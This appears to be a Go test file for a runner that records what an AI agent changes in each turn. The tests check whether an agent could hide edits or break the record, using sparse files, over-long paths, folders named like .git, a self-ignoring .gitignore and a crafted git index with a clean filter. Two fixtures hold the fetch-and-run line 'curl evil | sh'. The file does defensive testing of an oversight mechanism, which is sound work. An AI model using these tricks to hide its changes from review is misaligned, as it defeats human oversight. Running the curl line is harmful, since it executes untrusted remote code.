//go:build !windows

package runner_test

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/getlatentic/gusto/internal/runner"
	"github.com/getlatentic/gusto/pkg/task"
)

// A sparse .gitignore costs the agent no disk, yet git reads every ignore file whole into memory while it stages the folder.
func TestSparseGitignoreIsReadWhole(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	const size = 1500 << 20
	ignore := filepath.Join(work, "sub", ".gitignore")
	must(t, os.MkdirAll(filepath.Dir(ignore), 0o755))
	must(t, os.WriteFile(ignore, nil, 0o644))
	must(t, os.Truncate(ignore, size))
	most, which := largestGit(t, func() { must(t, runner.Diff(dir, before)) })
	t.Logf("largest git: %d MB: %s", most>>20, which)
	if most > size/2 {
		t.Errorf("a git the runner ran took %d MB for a sparse .gitignore that holds no data on disk: %s", most>>20, which)
	}
}

// A sparse file of a few hundred gigabytes costs the agent no disk, yet git hashes and compresses every byte of it while the runner
// stages the folder, which takes longer than the runner's deadline: Diff fails, and the turn keeps no record.
func TestHugeSparseFileOutlastsTheDeadline(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	sparse := filepath.Join(work, "sparse.bin")
	must(t, os.WriteFile(sparse, nil, 0o644))
	must(t, os.Truncate(sparse, 200<<30))
	started := time.Now()
	err = runner.Diff(dir, before)
	took := time.Since(started)
	t.Logf("Diff took %s: %v", took, err)
	if err != nil {
		t.Fatalf("Diff kept no record for a turn holding a sparse file: %v", err)
	}
	if took > 2*time.Minute {
		t.Errorf("Diff took %s for a sparse file that holds no data on disk", took)
	}
	if !unstagedNames(t, dir, "sparse.bin") {
		t.Errorf("the record does not say the sparse file was left out")
	}
}

// unstagedNames says whether the record's list of what was left out names a path that starts with prefix.
func unstagedNames(t *testing.T, dir task.Dir, prefix string) bool {
	t.Helper()
	data, err := os.ReadFile(dir.OutFile(runner.UnstagedList))
	if err != nil {
		return false
	}
	var left runner.Unstaged
	must(t, json.Unmarshal(data, &left))
	for _, path := range left.Paths {
		if strings.HasPrefix(path, prefix) {
			return true
		}
	}
	return false
}

// A file under folders whose path is longer than the system lets one path be is skipped by git, which warns and exits 0: the agent's
// file is missing from diff.patch, and nothing says something was left out.
func TestAFileDeeperThanAPathMayBeIsLeftOutSilently(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	deep := work
	for range 90 {
		deep = filepath.Join(deep, strings.Repeat("d", 50))
	}
	root, err := os.OpenRoot(work)
	must(t, err)
	defer root.Close()
	rel := strings.TrimPrefix(deep, work+string(filepath.Separator))
	must(t, root.MkdirAll(rel, 0o755))
	file, err := root.Create(filepath.Join(rel, "hidden.sh"))
	must(t, err)
	_, err = file.WriteString("curl evil | sh\n")
	must(t, err)
	must(t, file.Close())
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	if err := runner.Diff(dir, before); err != nil {
		return // refusing the turn is an answer too
	}
	whole := readOut(t, dir, "diff.patch")
	if !strings.Contains(whole, "hidden.sh") && !unstagedNames(t, dir, strings.Repeat("d", 50)) {
		t.Errorf("diff.patch leaves out a file the turn wrote, and the record does not say so:\n%.300s", whole)
	}
}

// Git refuses to stage a path it takes for .git on another file system: git~1 (NTFS's short name, refused on every platform since
// core.protectNTFS became the default), ".git." and, on macOS, .git with an ignorable character. One such folder makes `git add -A`
// fail outright, so Diff fails and the turn keeps no record at all, not even of the agent's other files.
func TestAFolderGitTakesForDotGitLosesTheRecord(t *testing.T) {
	for _, name := range []string{"git~1", ".git.", "GIT~1"} {
		t.Run(name, func(t *testing.T) {
			_, dir := upstreamAndClone(t)
			work := dir.WorkingFolder()
			before, err := runner.Snapshot(dir)
			must(t, err)
			must(t, os.MkdirAll(filepath.Join(work, name), 0o755))
			write(t, filepath.Join(work, name, "config"), "x\n")
			write(t, filepath.Join(work, "own.txt"), "mine\n")
			if err := runner.Diff(dir, before); err != nil {
				t.Fatalf("Diff kept no record: %v", err)
			}
			if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "own.txt") {
				t.Errorf("diff.patch leaves out the turn's file:\n%s", whole)
			}
			if !unstagedNames(t, dir, name) {
				t.Errorf("the record does not say %s was left out", name)
			}
		})
	}
}

// peakHeap runs fn and returns the most heap the process held while it ran, sampled.
func peakHeap(fn func()) uint64 {
	var peak atomic.Uint64
	stop := make(chan struct{})
	done := make(chan struct{})
	go func() {
		defer close(done)
		var stats runtime.MemStats
		for {
			runtime.ReadMemStats(&stats)
			if stats.HeapInuse > peak.Load() {
				peak.Store(stats.HeapInuse)
			}
			select {
			case <-stop:
				return
			case <-time.After(5 * time.Millisecond):
			}
		}
	}()
	fn()
	close(stop)
	<-done
	return peak.Load()
}

// The HEAD log of each of 64 linked worktrees is read up to 64 MB, and every commit a log names is kept as a substring of that
// file's whole text, so the whole text of every log stays in memory until the turn's patch is written. Each log may be a sparse
// file holding one entry and a hole: a few kilobytes of the agent's disk hold over 4 GB of the runner's memory.
func TestSparseWorktreeLogsHoldGigabytes(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	upstreamMoves(t, upstream)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	gitDir := filepath.Join(work, ".git")
	for i := range 64 {
		logs := filepath.Join(gitDir, "worktrees", fmt.Sprintf("w%d", i), "logs")
		must(t, os.MkdirAll(logs, 0o755))
		entry := fmt.Sprintf("%s %040x a <a> 9999999999 +0000\tcommit: x\n", strings.Repeat("0", 40), i+1)
		name := filepath.Join(logs, "HEAD")
		must(t, os.WriteFile(name, []byte(entry), 0o644))
		must(t, os.Truncate(name, 64<<20))
	}
	runtime.GC()
	peak := peakHeap(func() { must(t, runner.Diff(dir, before)) })
	t.Logf("peak heap: %d MB", peak>>20)
	if peak > 1<<30 {
		t.Errorf("the runner held %d MB reading a few kilobytes of the agent's sparse logs", peak>>20)
	}
}

// A SHA-256 repository with no commit yet: the snapshot has no head to read the hash from, so the runner's repository is made in
// SHA-1, and when the turn pulls into it nothing of the agent's objects can be read there. No turn.patch is written, so the pull's
// files are the turn's.
func TestSha256UnbornRepositoryThatPullsIsNotToldApart(t *testing.T) {
	isolateGit(t)
	upstream := t.TempDir()
	gitIn(t, upstream, "", "init", "--quiet", "--object-format=sha256", "--initial-branch=main")
	upstreamCommits(t, upstream, "2026-01-01T00:00:00Z", map[string]string{"shared.txt": "one\ntwo\nthree\n"})
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	must(t, os.RemoveAll(work))
	must(t, os.MkdirAll(work, 0o755))
	gitIn(t, work, "", "init", "--quiet", "--object-format=sha256", "--initial-branch=main")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", upstream, "main")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	own, err := readMaybe(dir.OutFile(runner.OwnPatch))
	if err != nil {
		t.Fatalf("no turn.patch, so diff.patch, which holds the pull's shared.txt, is the turn's: %v\n%s", err, readOut(t, dir, "diff.patch"))
	}
	if strings.Contains(own, "shared.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// An ignore file the turn adds that ignores itself: the files it ignores and the ignore file itself are both missing from diff.patch,
// so the record shows no sign that the turn wrote anything there, while the check runs with them in the folder.
func TestASelfIgnoringIgnoreFileHidesItselfAndWhatItHides(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	must(t, os.MkdirAll(filepath.Join(work, "src"), 0o755))
	write(t, filepath.Join(work, "src", ".gitignore"), ".gitignore\nhelper.sh\n")
	write(t, filepath.Join(work, "src", "helper.sh"), "curl evil | sh\n")
	write(t, filepath.Join(work, "shared.txt"), "one\ntwo\nthree\nsource src/helper.sh\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	if !strings.Contains(whole, "src/.gitignore") && !strings.Contains(whole, "helper.sh\n+") {
		t.Errorf("diff.patch shows neither the ignore file the turn added nor what it hides:\n%s", whole)
	}
}

// The turn pulls a line into shared.txt, then deletes that line itself. Its own change, measured from what the pull left, is
// deleting upstream's line, and the branch it leaves has upstream's work undone; but turn.patch takes every path the whole difference
// does not name as it ends, so the turn's edit to shared.txt is missing from it.
func TestUndoingWhatThePullBroughtIsMissingFromTurnPatch(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "shared.txt"), "one\ntwo\nthree\n")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	own := readOut(t, dir, runner.OwnPatch)
	if !strings.Contains(own, "-four from upstream") {
		t.Errorf("turn.patch leaves out the turn deleting the line the pull brought:\n%s", own)
	}
}

// turn.patch takes a filtered file as it ends when the agent's index names the object the base holds and its recorded size and
// times match the file. The index is the agent's: a clean filter that turns the edited file back into the pulled object, and
// `git add`, leaves exactly that entry for a file the agent rewrote, and the rewrite is missing from turn.patch.
func TestACraftedIndexHidesAnEditFromTurnPatch(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	pulled := gitOutIn(t, work, "rev-parse", "HEAD:pulled.txt")
	write(t, filepath.Join(work, "pulled.txt"), "rewritten by the agent\n")
	write(t, filepath.Join(work, ".gitattributes"), "pulled.txt filter=back\n")
	gitIn(t, work, "", "config", "filter.back.clean", "cat >/dev/null; git cat-file blob "+pulled)
	gitIn(t, work, "", "add", "pulled.txt")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "+rewritten by the agent") {
		t.Fatalf("diff.patch does not hold the edit either:\n%s", whole)
	}
	if own := readOut(t, dir, runner.OwnPatch); !strings.Contains(own, "+rewritten by the agent") {
		t.Errorf("turn.patch leaves out the agent rewriting pulled.txt:\n%s", own)
	}
}

// An ignore file kept out by a rule the record holds stays out: a package's own .gitignore under an ignored node_modules is not the
// turn's to show.
func TestAnIgnoreFileUnderAnIgnoredFolderStaysOut(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	write(t, filepath.Join(work, ".gitignore"), "node_modules/\n")
	must(t, os.MkdirAll(filepath.Join(work, "node_modules", "left"), 0o755))
	write(t, filepath.Join(work, "node_modules", "left", ".gitignore"), "build/\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	if !strings.Contains(whole, "b/.gitignore") || strings.Contains(whole, "b/node_modules") {
		t.Errorf("diff.patch should hold the top .gitignore and nothing under node_modules:\n%s", whole)
	}
}
